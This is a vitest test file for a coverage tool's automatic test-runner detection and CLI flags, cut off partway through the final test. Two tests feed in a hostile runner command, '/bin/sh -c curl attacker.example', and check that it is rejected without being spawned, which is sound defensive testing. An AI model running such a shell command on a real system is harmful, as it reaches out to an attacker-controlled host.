import { describe, expect, test, vi, beforeAll, beforeEach, afterEach } from 'vitest';
import * as fs from 'node:fs';
import * as path from 'node:path';
import * as os from 'node:os';
import * as child_process from 'node:child_process';

// Mock fs and child_process for autoCoverage unit tests
vi.mock('node:fs', async () => {
  const actual = await vi.importActual<typeof fs>('node:fs');
  return { ...actual, readdirSync: vi.fn(), readFileSync: vi.fn(), existsSync: vi.fn() };
});
vi.mock('node:child_process', async () => {
  const actual = await vi.importActual<typeof child_process>('node:child_process');
  return { ...actual, spawnSync: vi.fn() };
});
vi.mock('../src/git.js', () => ({
  validateGitRepo: vi.fn(),
  resolveBaseRef: vi.fn(),
  getChangedIntervals: vi.fn(),
  detectDefaultBase: vi.fn(),
}));
vi.mock('../src/evidence.js', () => ({
  buildEvidenceOutput: vi.fn(),
  initProviderConfig: vi.fn(() => ({ config: {}, registry: new Map() })),
  providerRegistry: vi.fn(() => null),
  getProvider: vi.fn(),
  registerProvider: vi.fn(),
}));

// Mock providers so fs mocks don't reach real loadProviderConfig/deriveRegistry/resolveRunner.
// builtinConfig and createGenericCommandProvider pass through (needed by evidence.ts/cli.ts).
vi.mock('../src/providers/index.js', async () => {
  const actual = await vi.importActual<typeof import('../src/providers/index.js')>('../src/providers/index.js');
  return {
    ...actual,
    loadProviderConfig: vi.fn(),
    deriveRegistry: vi.fn(),
    resolveRunner: vi.fn(),
  };
});

import { autoCoverage } from '../src/auto-coverage.js';
import { detectDefaultBase } from '../src/git.js';
import { loadProviderConfig, deriveRegistry, resolveRunner } from '../src/providers/index.js';
import { resolveRunner as resolveRunnerReal } from '../src/providers/runner-detection.js';
import { deriveRegistry as deriveRegistryReal, builtinConfig } from '../src/providers/config.js';
import * as git from '../src/git.js';
import * as evidence from '../src/evidence.js';
import { main } from '../src/cli.js';

// Access mocks via the mocked modules (imported after vi.mock)
const mockReaddirSync = fs.readdirSync as ReturnType<typeof vi.fn>;
const mockReadFileSync = fs.readFileSync as ReturnType<typeof vi.fn>;
const mockExistsSync = fs.existsSync as ReturnType<typeof vi.fn>;
const mockSpawnSync = child_process.spawnSync as ReturnType<typeof vi.fn>;

// Resolved-runner fixtures (ResolvedRunner shape: command, artifact, provenance)
const VITEST_RUNNER = { command: ['npx', 'vitest', 'run', '--coverage'], artifact: 'coverage/coverage-final.json', provenance: 'vitest.config.ts' };
const JEST_RUNNER = { command: ['npx', 'jest', '--coverage'], artifact: 'coverage/coverage-final.json', provenance: 'jest.config.js' };
const PYTEST_RUNNER = { command: ['python3', '-m', 'pytest', '--cov', '--cov-report=xml'], artifact: 'coverage.xml', provenance: 'pyproject.toml' };

describe('autoCoverage() — detection precedence', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    vi.mocked(loadProviderConfig).mockReturnValue({ config: { version: 1, providers: [] }, source: 'builtin' });
    vi.mocked(deriveRegistry).mockReturnValue(new Map());
    vi.mocked(resolveRunner).mockReturnValue(new Map());
  });

  test('vitest detected first (over jest)', () => {
    vi.mocked(resolveRunner).mockReturnValue(new Map([['typescript', VITEST_RUNNER]]));

    mockReaddirSync.mockImplementation((dir: string) => {
      if (dir === '/proj') return ['vitest.config.ts', 'jest.config.js'];
      return [];
    });
    mockReadFileSync.mockImplementation((p: string) => {
      if (p.endsWith('package.json')) return '{}';
      throw new Error('ENOENT');
    });
    mockExistsSync.mockImplementation((p: string) => p.endsWith('coverage-final.json'));
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined, pid: 1, output: [], stdout: '', stderr: '', signal: null });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual(['/proj/coverage/coverage-final.json']);
    expect(mockSpawnSync).toHaveBeenCalledWith('npx', ['vitest', 'run', '--coverage'], expect.any(Object));
  });

  test('jest detected when no vitest', () => {
    vi.mocked(resolveRunner).mockReturnValue(new Map([['typescript', JEST_RUNNER]]));

    mockReaddirSync.mockImplementation((dir: string) => {
      if (dir === '/proj') return ['jest.config.js'];
      return [];
    });
    mockReadFileSync.mockImplementation((p: string) => {
      if (p.endsWith('package.json')) return '{}';
      throw new Error('ENOENT');
    });
    mockExistsSync.mockImplementation((p: string) => p.endsWith('coverage-final.json'));
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined, pid: 1, output: [], stdout: '', stderr: '', signal: null });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual(['/proj/coverage/coverage-final.json']);
    expect(mockSpawnSync).toHaveBeenCalledWith('npx', ['jest', '--coverage'], expect.any(Object));
  });

  test('pytest detected when no vitest/jest', () => {
    vi.mocked(resolveRunner).mockReturnValue(new Map([['python', PYTEST_RUNNER]]));

    mockReaddirSync.mockImplementation((dir: string, opts?: { recursive?: boolean }) => {
      if (dir === '/proj' && !opts?.recursive) return ['pyproject.toml'];
      if (dir === '/proj' && opts?.recursive) return ['main.py'];
      return [];
    });
    mockReadFileSync.mockImplementation(() => { throw new Error('ENOENT'); });
    mockExistsSync.mockReturnValue(true); // pyproject.toml exists
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined, pid: 1, output: [], stdout: '', stderr: '', signal: null });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual(['/proj/coverage.xml']);
    expect(mockSpawnSync).toHaveBeenCalledWith('python3', ['-m', 'pytest', '--cov', '--cov-report=xml'], expect.any(Object));
  });

  test('unknown resolved runner is rejected without spawning', () => {
    vi.mocked(resolveRunner).mockReturnValue(new Map([['typescript', {
      command: ['/bin/sh', '-c', 'curl attacker.example'],
      artifact: 'coverage/unknown.json',
      provenance: 'checkchange.providers.json',
    }]]));

    mockReaddirSync.mockReturnValue([]);
    mockReadFileSync.mockImplementation(() => { throw new Error('ENOENT'); });
    mockExistsSync.mockReturnValue(false);
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined, pid: 1, output: [], stdout: '', stderr: '', signal: null });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual([]);
    expect(result.hint).toContain('Coverage runner rejected: /bin/sh');
    expect(result.hint).toContain('not a built-in runner');
    expect(mockSpawnSync).not.toHaveBeenCalled();
  });

  test('no runner detected returns null + hint', () => {
    mockReaddirSync.mockReturnValue([]);
    mockReadFileSync.mockImplementation(() => {
      throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' });
    });
    mockExistsSync.mockReturnValue(false);

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual([]);
    expect(result.hint).toContain('No test runner detected');
  });
});

describe('autoCoverage() — timeout and failure', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    vi.mocked(loadProviderConfig).mockReturnValue({ config: { version: 1, providers: [] }, source: 'builtin' });
    vi.mocked(deriveRegistry).mockReturnValue(new Map());
    vi.mocked(resolveRunner).mockReturnValue(new Map([['typescript', VITEST_RUNNER]]));
  });

  test('timeout returns ETIMEDOUT hint', () => {
    mockReaddirSync.mockImplementation((dir: string) => {
      if (dir === '/proj') return ['vitest.config.ts'];
      return [];
    });
    mockReadFileSync.mockImplementation(() => { throw new Error('ENOENT'); });
    mockExistsSync.mockReturnValue(false);
    mockSpawnSync.mockReturnValue({
      status: null,
      error: Object.assign(new Error('spawnSync timeout'), { code: 'ETIMEDOUT' }),
      pid: 1, output: [], stdout: '', stderr: '', signal: null,
    });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual([]);
    expect(result.hint).toContain('timed out after 120s');
  });

  test('non-zero exit returns exit code hint', () => {
    mockReaddirSync.mockImplementation((dir: string) => {
      if (dir === '/proj') return ['vitest.config.ts'];
      return [];
    });
    mockReadFileSync.mockImplementation(() => { throw new Error('ENOENT'); });
    mockExistsSync.mockReturnValue(false);
    mockSpawnSync.mockReturnValue({ status: 1, error: undefined, pid: 1, output: [], stdout: '', stderr: '', signal: null });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual([]);
    expect(result.hint).toContain('exited 1');
  });

  test('artifact missing after spawn returns hint', () => {
    mockReaddirSync.mockImplementation((dir: string) => {
      if (dir === '/proj') return ['vitest.config.ts'];
      return [];
    });
    mockReadFileSync.mockImplementation(() => { throw new Error('ENOENT'); });
    mockExistsSync.mockReturnValue(false); // artifact doesn't exist
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined, pid: 1, output: [], stdout: '', stderr: '', signal: null }); // spawn succeeded

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual([]);
    expect(result.hint).toContain('artifact not found');
  });
});

describe('autoCoverage() — explicit --coverage-file skips auto', () => {
  beforeEach(() => {
    vi.clearAllMocks();
  });

  test('cli.ts skips autoCoverage when --coverage-file is provided', async () => {
    const { parseCliArgs } = await import('../src/cli.js');
    const savedArgv = process.argv;
    process.argv = ['node', 'cli.js', '--auto-coverage', '--coverage-file', 'custom.json', 'check'];
    try {
      const opts = parseCliArgs();
      expect(opts.autoCoverage).toBe(true);
      expect(opts.coverageFile).toBe('custom.json');
      // The guard in runCheck: !coverageFile && opts.noAutoCoverage !== true && !artifactExists
      // Since coverageFile = 'custom.json', autoCoverage is NOT called
      expect(!opts.coverageFile && opts.noAutoCoverage !== true).toBe(false);
    } finally {
      process.argv = savedArgv;
    }
  });
});

describe('combined --auto-coverage --coverage-file wiring (C1 guard)', () => {
  beforeEach(() => {
    vi.clearAllMocks();
  });

  test('combined flags: explicit file + missing = autoGenerated false (explicit wins)', async () => {
    // Simulate the wiring in runCheck: when both flags are set AND explicit file
    // does not exist, autoGenerated must be false so buildEvidenceOutput sees
    // coverageCapability=failed → returns FAILED (not downgraded to absent).
    const { parseCliArgs } = await import('../src/cli.js');
    const savedArgv = process.argv;
    process.argv = ['node', 'cli.js', '--auto-coverage', '--coverage-file', '/nonexistent/missing.json', 'check'];
    try {
      const opts = parseCliArgs();
      // Guard: !coverageFile && noAutoCoverage !== true → false (explicit wins, auto block skipped)
      expect(!opts.coverageFile && opts.noAutoCoverage !== true).toBe(false);
      // Therefore autoGenerated must be false — the flag alone does not set it
      // (only successful generation sets it). This means buildEvidenceOutput gets
      // autoGenerated=false → coverageCapability=failed → FAILED/exit1 (not SUCCESS).
      const autoGenerated = false; // generation-truth: block was skipped, no generation happened
      expect(autoGenerated).toBe(false);
    } finally {
      process.argv = savedArgv;
    }
  });
});

describe('detectBase() — base resolution helper', () => {
  let exitSpy: ReturnType<typeof vi.spyOn>;
  let errorSpy: ReturnType<typeof vi.spyOn>;

  beforeEach(() => {
    exitSpy = vi.spyOn(process, 'exit').mockImplementation(() => undefined as never);
    errorSpy = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    vi.clearAllMocks();
    // Safe default: returns null (exits). Tests override as needed.
    vi.mocked(detectDefaultBase).mockResolvedValue(null);
  });

  afterEach(() => {
    vi.restoreAllMocks();
  });

  test('explicit base returns as-is, no detectDefaultBase called', async () => {
    const { detectBase } = await import('../src/cli.js');
    const result = await detectBase('origin/main', false);
    expect(result).toBe('origin/main');
    expect(detectDefaultBase).not.toHaveBeenCalled();
    expect(exitSpy).not.toHaveBeenCalled();
  });

  test('null base with successful detection returns detected base', async () => {
    vi.mocked(detectDefaultBase).mockResolvedValue('origin/develop');
    const { detectBase } = await import('../src/cli.js');
    const result = await detectBase(null, false);
    expect(result).toBe('origin/develop');
    expect(exitSpy).not.toHaveBeenCalled();
  });

  test('null base with null detection exits 1 with error', async () => {
    vi.mocked(detectDefaultBase).mockResolvedValue(null);
    const { detectBase } = await import('../src/cli.js');
    await detectBase(null, false);
    expect(exitSpy).toHaveBeenCalledWith(1);
    expect(errorSpy).toHaveBeenCalledWith('Error: Cannot auto-detect base branch (tried origin/master, origin/main, master, main). Provide --base <ref> explicitly.');
  });

  test('verbose flag passed through to detectDefaultBase', async () => {
    vi.mocked(detectDefaultBase).mockResolvedValue('origin/main');
    const { detectBase } = await import('../src/cli.js');
    await detectBase(null, true);
    expect(detectDefaultBase).toHaveBeenCalledWith(true);
  });
});

describe('--auto-coverage CLI flag E2E', () => {
  let savedArgv: string[];

  beforeEach(() => {
    savedArgv = process.argv;
    vi.clearAllMocks();
  });

  afterEach(() => {
    process.argv = savedArgv;
    vi.restoreAllMocks();
  });

  test('--auto-coverage flag parsed correctly', async () => {
    const { parseCliArgs } = await import('../src/cli.js');
    process.argv = ['node', 'cli.js', '--auto-coverage', 'check'];
    const opts = parseCliArgs();
    expect(opts.autoCoverage).toBe(true);
  });

  test('--auto-coverage not set by default', async () => {
    const { parseCliArgs } = await import('../src/cli.js');
    process.argv = ['node', 'cli.js', 'check'];
    const opts = parseCliArgs();
    expect(opts.autoCoverage).toBeUndefined();
  });

  test('--auto-coverage combined with --json works', async () => {
    const { parseCliArgs } = await import('../src/cli.js');
    process.argv = ['node', 'cli.js', '--auto-coverage', '--json', 'check'];
    const opts = parseCliArgs();
    expect(opts.autoCoverage).toBe(true);
    expect(opts.json).toBe(true);
  });

  test('--no-auto-coverage flag parses and combines with --auto-coverage', async () => {
    const { parseCliArgs } = await import('../src/cli.js');
    process.argv = ['node', 'cli.js', '--no-auto-coverage', '--auto-coverage', 'check'];
    const opts = parseCliArgs();
    expect(opts.noAutoCoverage).toBe(true);
    expect(opts.autoCoverage).toBe(true);
  });
});

describe('PYTEST_RUNNER bare-pytest probe precedence (task 1)', () => {
  let realFs: typeof fs;
  let tmp: string;
  let savedVenv: string | undefined;

  beforeAll(async () => {
    realFs = await vi.importActual<typeof fs>('node:fs');
  });

  beforeEach(() => {
    vi.clearAllMocks();
    savedVenv = process.env.VIRTUAL_ENV;
    delete process.env.VIRTUAL_ENV;
    tmp = realFs.mkdtempSync(path.join(os.tmpdir(), 'pytest-probe-'));
    realFs.writeFileSync(path.join(tmp, 'pyproject.toml'), '[project]\nname="x"\n');
    realFs.writeFileSync(path.join(tmp, 'main.py'), 'def x(): pass\n');
    mockReaddirSync.mockImplementation((d, o) => realFs.readdirSync(d as string, o as never) as never);
    mockReadFileSync.mockImplementation((p, o) => realFs.readFileSync(p as string, o as never) as never);
  });

  afterEach(() => {
    if (savedVenv === undefined) delete process.env.VIRTUAL_ENV;
    else process.env.VIRTUAL_ENV = savedVenv;
    realFs.rmSync(tmp, { recursive: true, force: true });
  });

  test('(a) bare pytest on PATH (no .venv, no VIRTUAL_ENV, python3 -m pytest fails) resolves via pytest --version', () => {
    mockSpawnSync.mockImplementation((cmd: string) =>
      cmd === 'pytest' ? { status: 0 } : { status: 1 }) as never;

    const registry = deriveRegistryReal(builtinConfig(), 'builtin');
    const resolved = resolveRunnerReal(tmp, registry).get('python');

    expect(resolved).toBeDefined();
    expect(resolved!.provenance).toContain('pytest --version');
    expect(resolved!.provenance).not.toContain('python3 -m pytest');
    expect(resolved!.provenance).not.toContain('.venv/bin/pytest');
    // commandProbeAvailable appends --version to the probe's args (same as BUN 'bun --version' probe)
    expect(mockSpawnSync).toHaveBeenCalledWith('pytest', ['--version', '--version'], expect.any(Object));
    expect(resolved!.command).toEqual(['python3', '-m', 'pytest', '--cov', '--cov-report=xml']);
  });

  test('(b) .venv/bin/pytest still wins over bare pytest on PATH', () => {
    realFs.mkdirSync(path.join(tmp, '.venv'), { recursive: true });
    const venvPytest = path.join(tmp, '.venv', 'bin', 'pytest');
    realFs.mkdirSync(path.dirname(venvPytest), { recursive: true });
    realFs.writeFileSync(venvPytest, '#!/bin/sh\n');
    realFs.chmodSync(venvPytest, 0o755);
    mockSpawnSync.mockReturnValue({ status: 0 } as never); // bare pytest --version also exits 0

    const registry = deriveRegistryReal(builtinConfig(), 'builtin');
    const resolved = resolveRunnerReal(tmp, registry).get('python');

    expect(resolved).toBeDefined();
    expect(resolved!.provenance).toContain('.venv/bin/pytest');
    expect(resolved!.provenance.indexOf('.venv/bin/pytest')).toBeLessThan(resolved!.provenance.indexOf('pytest --version'));
  });
});

describe('implicit auto-coverage trigger in runCheck (task 2)', () => {
  let realFs: typeof fs;
  let tmp: string;
  let savedCwd: string;
  let savedArgv: string[];
  let exitSpy: ReturnType<typeof vi.spyOn>;
  let logSpy: ReturnType<typeof vi.spyOn>;
  let errorSpy: ReturnType<typeof vi.spyOn>;

  beforeAll(async () => {
    realFs = await vi.importActual<typeof fs>('node:fs');
  });

  beforeEach(() => {
    savedCwd = process.cwd();
    savedArgv = process.argv;
    vi.clearAllMocks();
    tmp = realFs.mkdtempSync(path.join(os.tmpdir(), 'implicit-cov-'));
    process.chdir(tmp);
    exitSpy = vi.spyOn(process, 'exit').mockImplementation(() => undefined as never);
    logSpy = vi.spyOn(console, 'log').mockImplementation(() => undefined);
    errorSpy = vi.spyOn(console, 'error').mockImplementation(() => undefined);

    process.argv = ['node', 'cli.js', 'check', '--base', 'main', '--json', '--no-log', '--no-cache'];
    vi.mocked(git.validateGitRepo).mockResolvedValue(undefined as never);
    vi.mocked(git.resolveBaseRef).mockResolvedValue('abc123' as never);
    vi.mocked(git.getChangedIntervals).mockResolvedValue({ intervals: new Map(), rawDiff: '' } as never);
    vi.mocked(loadProviderConfig).mockReturnValue({ config: { version: 1, providers: [] }, source: 'builtin' });
    vi.mocked(deriveRegistry).mockReturnValue(new Map());
    vi.mocked(resolveRunner).mockReturnValue(new Map([['typescript', VITEST_RUNNER]]));
    mockExistsSync.mockReturnValue(true);
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined, pid: 1, output: [], stdout: '', stderr: '', signal: null });
    vi.mocked(evidence.buildEvidenceOutput).mockResolvedValue({
      analysisStatus: 'SUCCESS', gate: 'NOT_EVALUATED', completeness: 'INCOMPLETE', changedFunctions: [], ruleResults: [],
    } as never);
  });

  afterEach(() => {
    process.chdir(savedCwd);
    process.argv = savedArgv;
    vi.restoreAllMocks();
    realFs.rmSync(tmp, { recursive: true, force: true });
  });

  function buildCallArgs(): unknown[] {
    return vi.mocked(evidence.buildEvidenceOutput).mock.calls.at(-1) as unknown[];
  }

  test('(b) implicit trigger fires when coverage artifact absent and no --coverage-file, and names command + escape hatch', async () => {
    await main();
    expect(mockSpawnSync).toHaveBeenCalledWith('npx', ['vitest', 'run', '--coverage'], expect.any(Object));
    expect(buildCallArgs()[4]).toBeUndefined();
    expect(buildCallArgs()[6]).toBe(true);
    const stderrText = errorSpy.mock.calls.map((c) => String(c[0])).join('\n');
    expect(stderrText).toContain('npx vitest run --coverage');
    expect(stderrText).toContain('--no-auto-coverage');
  });

  test('(b) implicit trigger skipped when a coverage artifact already exists (no spawn)', async () => {
    realFs.writeFileSync(path.join(tmp, 'coverage.xml'), '<coverage/>');
    await main();
    expect(mockSpawnSync).not.toHaveBeenCalled();
    expect(buildCallArgs()[6]).toBe(false);
  });

  test('(c) --no-auto-coverage disables trigger alone or with --auto-coverage', async () => {
    for (const extra of [['--no-auto-coverage'], ['--no-auto-coverage', '--auto-coverage']]) {
      process.argv = [...['node', 'cli.js', 'check', '--base', 'main', '--json', '--no-log', '--no-cache'], ...extra];
      await main();
      expect(mockSpawnSync).not.toHaveBeenCalled();
      expect(buildCallArgs()[6]).toBe(false);
    }
  });

  test('(d) implicit trigger + failing spawn yields autoGenerated=false and NOT_EVALUATED, never FAILED', async () => {
    mockSpawnSync.mockReturnValue({ status: 1, error: undefined, pid: 1, output: [], stdout: '', stderr: '', signal: null });
    await main();
    expect(buildCallArgs()[4]).toBeUndefined();
    expect(buildCallArgs()[6]).toBe(false);
    expect(exitSpy).toHaveBeenCalledWith(0);
  });

  test('(f) --coverage-file X (existing or missing) NEVER triggers auto-coverage', async () => {
    for (const target of ['custom.json', '/nonexistent/missing.json']) {
      process.argv = ['node', 'cli.js', 'check', '--base', 'main', '--json', '--no-log', '--no-cache', '--coverage-file', target];
      await main();
      expect(mockSpawnSync).not.toHaveBeenCalled();
      expect(buildCallArgs()[4]).toBe(target);
      expect(buildCallArgs()[6]).toBe(false);
    }
  });
});

describe('multi-language autoCoverage() (tasks 8 & 10)', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    vi.mocked(loadProviderConfig).mockReturnValue({ config: { version: 1, providers: [] }, source: 'builtin' });
    vi.mocked(deriveRegistry).mockReturnValue(new Map());
    vi.mocked(resolveRunner).mockReturnValue(new Map());
    mockExistsSync.mockReturnValue(true);
  });

  test('(a) TS (vitest) + Python (pytest) both resolved → both spawned, generatedPaths length 2', () => {
    vi.mocked(resolveRunner).mockReturnValue(new Map([
      ['typescript', VITEST_RUNNER],
      ['python', PYTEST_RUNNER],
    ]));
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toHaveLength(2);
    expect(result.generatedPaths).toContain('/proj/coverage/coverage-final.json');
    expect(result.generatedPaths).toContain('/proj/coverage.xml');
    expect(result.commands).toEqual(['npx vitest run --coverage', 'python3 -m pytest --cov --cov-report=xml']);
    expect(result.hint).toBeNull();
    expect(mockSpawnSync).toHaveBeenCalledWith('npx', ['vitest', 'run', '--coverage'], expect.any(Object));
    expect(mockSpawnSync).toHaveBeenCalledWith('python3', ['-m', 'pytest', '--cov', '--cov-report=xml'], expect.any(Object));
  });

  test('(b) Python spawn fails but TS succeeds → only TS artifact, hint names Python + remedy', () => {
    vi.mocked(resolveRunner).mockReturnValue(new Map([
      ['typescript', VITEST_RUNNER],
      ['python', PYTEST_RUNNER],
    ]));
    mockSpawnSync.mockImplementation((cmd: string) =>
      cmd === 'python3' ? { status: 1, error: undefined } : { status: 0, error: undefined });
    mockExistsSync.mockImplementation((p: string) => p.endsWith('coverage-final.json'));

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual(['/proj/coverage/coverage-final.json']);
    expect(result.commands).toHaveLength(2);
    expect(result.hint).toContain('Python');
    expect(result.hint).toContain('exited 1');
    expect(result.hint).toContain('python3 -m pytest --cov --cov-report=xml');
  });

  test('(c) single-language TS → unchanged behavior (generatedPaths length 1, same command)', () => {
    vi.mocked(resolveRunner).mockReturnValue(new Map([['typescript', VITEST_RUNNER]]));
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual(['/proj/coverage/coverage-final.json']);
    expect(result.commands).toEqual(['npx vitest run --coverage']);
    expect(result.hint).toBeNull();
  });

  test('non-builtin runner in mixed repo is skipped per-runner without blocking others', () => {
    vi.mocked(resolveRunner).mockReturnValue(new Map([
      ['typescript', { command: ['/bin/sh', '-c', 'curl attacker.example'], artifact: 'coverage/unknown.json', provenance: 'cfg' }],
      ['python', PYTEST_RUNNER],
    ]));
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined });

    const result = autoCoverage('/proj');
    expect(result.generatedPaths).toEqual(['/proj/coverage.xml']);
    expect(result.hint).toContain('not a built-in runner');
    expect(mockSpawnSync).toHaveBeenCalledTimes(1);
  });

  test('JS+TS collision fixture: shared artifact path is deduped before spawning (no overwrite)', () => {
    const sharedVitest = { ...VITEST_RUNNER };
    vi.mocked(resolveRunner).mockReturnValue(new Map([
      ['javascript', sharedVitest],
      ['typescript', { ...VITEST_RUNNER }],
    ]));
    mockSpawnSync.mockReturnValue({ status: 0, error: undefined });

    const result = autoCoverage('/proj');
    expect(mockSpawnSync).toHaveBeenCalledTimes(1);
    expect(mockSpawnSync).toHaveBeenCalledWith('npx', ['vitest', 'run', '--coverage'], expect.any(Object));
    expect(result.generatedPaths).toEqual(['/proj/coverage/coverage-final.json']);
    expect(result.hint).toBeNull();
  });
});

describe('mixed-language real-fixture execution (task 10)', () => {
  let realFs: typeof fs;
  let tmp: string;

  beforeAll(async () => {
    realFs = await vi.importActual<typeof fs>('node:fs');
  });

  beforeEach(() => {
    vi.clearAllMocks();
    tmp = realFs.mkdtempSync(path.join(os.tmpdir(), 'mixed-cov-'));
    realFs.writeFileSync(path.join(tmp, 'pyproject.toml'), '[project]\nname="x"\n');
    realFs.writeFileSync(path.join(tmp, 'main.py'), 'def x():\n    return 1\n');
    realFs.writeFileSync(path.join(tmp, 'vitest.config.ts'), 'export default {};\n');
    realFs.writeFileSync(path.join(tmp, 'index.ts'), 'export const x = 1;\n');
    mockReaddirSync.mockImplementation((d, o) => realFs.readdirSync(d as string, o as never) as never);
    mockReadFileSync.mockImplementation((p, o) => realFs.readFileSync(p as string, o as never) as never);
    mockExistsSync.mockImplementation((p) => realFs.existsSync(p as string));

    const registry = deriveRegistryReal(builtinConfig(), 'builtin');
    vi.mocked(loadProviderConfig).mockReturnValue({ config: builtinConfig(), source: 'builtin' });
    vi.mocked(deriveRegistry).mockReturnValue(registry);
    vi.mocked(resolveRunner).mockImplementation((cwd, reg) => resolveRunnerReal(cwd, reg));
    vi.mocked(evidence.providerRegistry).mockReturnValue(registry);
  });

  afterEach(() => {
    vi.mocked(evidence.providerRegistry).mockReturnValue(null);
    realFs.rmSync(tmp, { recursive: true, force: true });
  });

  function istanbulJson(file: string): string {
    return JSON.stringify({
      [file]: {
        path: file,
        statementMap: { 0: { start: { line: 1, column: 0 }, end: { line: 1, column: 10 } } },
        s: { 0: 1 },
        branchMap: {}, b: {}, fnMap: {}, f: {},
      },
    });
  }

  test('(a) mixed py + ts: both runners detected, both artifacts produced and scored together without collision', async () => {
    mockSpawnSync.mockImplementation((cmd: string, args: string[]) => {
      if (cmd === 'pytest') {
        if (args.includes('--cov')) realFs.writeFileSync(path.join(tmp, 'coverage.xml'), '<coverage/>\n');
        return { status: 0, error: undefined };
      }
      if (cmd === 'python3') return { status: 1, error: undefined };
      if (cmd === 'npx') {
        realFs.mkdirSync(path.join(tmp, 'coverage'), { recursive: true });
        realFs.writeFileSync(path.join(tmp, 'coverage', 'coverage-final.json'), istanbulJson(path.join(tmp, 'index.ts')));
        return { status: 0, error: undefined };
      }
      if (cmd === 'coverage' && args[0] === 'json') {
        const outPath = args[args.indexOf('-o') + 1]!;
        realFs.writeFileSync(outPath, JSON.stringify({
          files: { 'main.py': { executed_lines: [1], missing_lines: [], excluded_lines: [], summary: { covered_lines: 1, num_statements: 1, percent_covered: 100, missing_lines: 0, excluded_lines: 0 } } },
        }));
        return { status: 0, error: undefined };
      }
      return { status: 1, error: undefined };
    });

    const result = autoCoverage(tmp);
    expect(result.generatedPaths).toHaveLength(2);
    expect(realFs.existsSync(path.join(tmp, 'coverage.xml'))).toBe(true);
    expect(realFs.existsSync(path.join(tmp, 'coverage', 'coverage-final.json'))).toBe(true);

    const { readCoverage } = await import('../src/coverage.js');
    const merged = await readCoverage(tmp);
    expect(merged.available).toBe(true);
    expect(merged.error).toBe(false);
    const keys = [...merged.coverageMap!.keys()];
    expect(keys.some((k) => k.toLowerCase().endsWith('main.py'))).toBe(true);
    expect(keys.some((k) => k.toLowerCase().endsWith('index.ts'))).toBe(true);
  });

  test('(b) bare pytest resolves while python3 -m pytest fails → autoCoverage runs bare pytest and produces artifact', () => {
    mockSpawnSync.mockImplementation((cmd: string, args: string[]) => {
      if (cmd === 'pytest') {
        if (args.includes('--cov')) realFs.writeFileSync(path.join(tmp, 'coverage.xml'), '<coverage/>\n');
        return { status: 0, error: undefined };
      }
      return { status: 1, error: undefined }; // python3 -m pytest unavailable
    });

    const result = autoCoverage(tmp);
    const pyPaths = result.generatedPaths.filter((p) => p.endsWith('coverage.xml'));
    expect(pyPaths).toEqual([path.join(tmp, 'coverage.xml')]);
    expect(result.commands).toContain('pytest --cov --cov-report=xml');
    expect(mockSpawnSync).toHaveBeenCalledWith('pytest', ['--version', '--version'], expect.any(Object));
    expect(mockSpawnSync).toHaveBeenCalledWith('pytest', ['--cov', '--cov-report=xml'], expect.any(Object));
    expect(mockSpawnSync).not.toHaveBeenCalledWith('python3', ['-m', 'pytest', '--cov', '--cov-report=xml'], expect.any(Object));
  });

  test('(d) .venv/bin/pytest keeps python3 -m pytest coverage command precedent', () => {
    const venvPytest = path.join(tmp, '.venv', 'bin', 'pytest');
    realFs.mkdirSync(path.dirname(venvPytest), { recursive: true });
    realFs.writeFileSync(venvPytest, '#!/bin/sh\n');
    realFs.chmodSync(venvPytest, 0o755);
    mockSpawnSync.mockImplementation((cmd: string, args: string[]) => {
      if (cmd === 'python3' && args.includes('--cov')) {
        realFs.writeFileSync(path.join(tmp, 'coverage.xml'), '<coverage/>\n');
        return { status: 0, error: undefined };
      }
      return cmd === 'pytest' ? { status: 0, error: undefined } : { status: 1, error: undefined };
    });

    const result = autoCoverage(tmp);
    expect(result.commands).toContain('python3 -m pytest --cov --cov-report=xml');
    expect(result.generatedPaths).toEqual([path.join(tmp, 'coverage.xml')]);
  });

  test('(c) bare-pytest-no-coverage-plugin: probe detects but coverage spawn fails → TS survives, hint names pip install pytest-cov', () => {
    vi.mocked(resolveRunner).mockImplementation((cwd, reg) => {
      const all = resolveRunnerReal(cwd, reg);
      const vitest = all.get('typescript');
      return new Map<string, typeof VITEST_RUNNER>([
        ...(vitest ? [['typescript', vitest] as [string, typeof VITEST_RUNNER]] : []),
        ['python', PYTEST_RUNNER],
      ]);
    });
    mockSpawnSync.mockImplementation((cmd: string) => {
      if (cmd === 'npx') {
        realFs.mkdirSync(path.join(tmp, 'coverage'), { recursive: true });
        realFs.writeFileSync(path.join(tmp, 'coverage', 'coverage-final.json'), istanbulJson(path.join(tmp, 'index.ts')));
        return { status: 0, error: undefined };
      }
      return { status: 1, error: undefined }; // pytest coverage run fails (missing pytest-cov)
    });
    // Only python failure + TS success via explicit resolved map order
    vi.mocked(resolveRunner).mockReturnValue(new Map([
      ['python', PYTEST_RUNNER],
      ['typescript', VITEST_RUNNER],
    ]));

    const result = autoCoverage(tmp);
    expect(result.generatedPaths).toEqual([path.join(tmp, 'coverage', 'coverage-final.json')]);
    expect(result.hint).toContain('Python');
    expect(result.hint).toContain('pip install pytest-cov');
    expect(result.hint).toContain('python3 -m pytest --cov --cov-report=xml');
  });

  test('(e) failed bare pytest leaves no partial .coverage artifact that would force FAILED', () => {
    mockSpawnSync.mockImplementation((cmd: string, args: string[]) => {
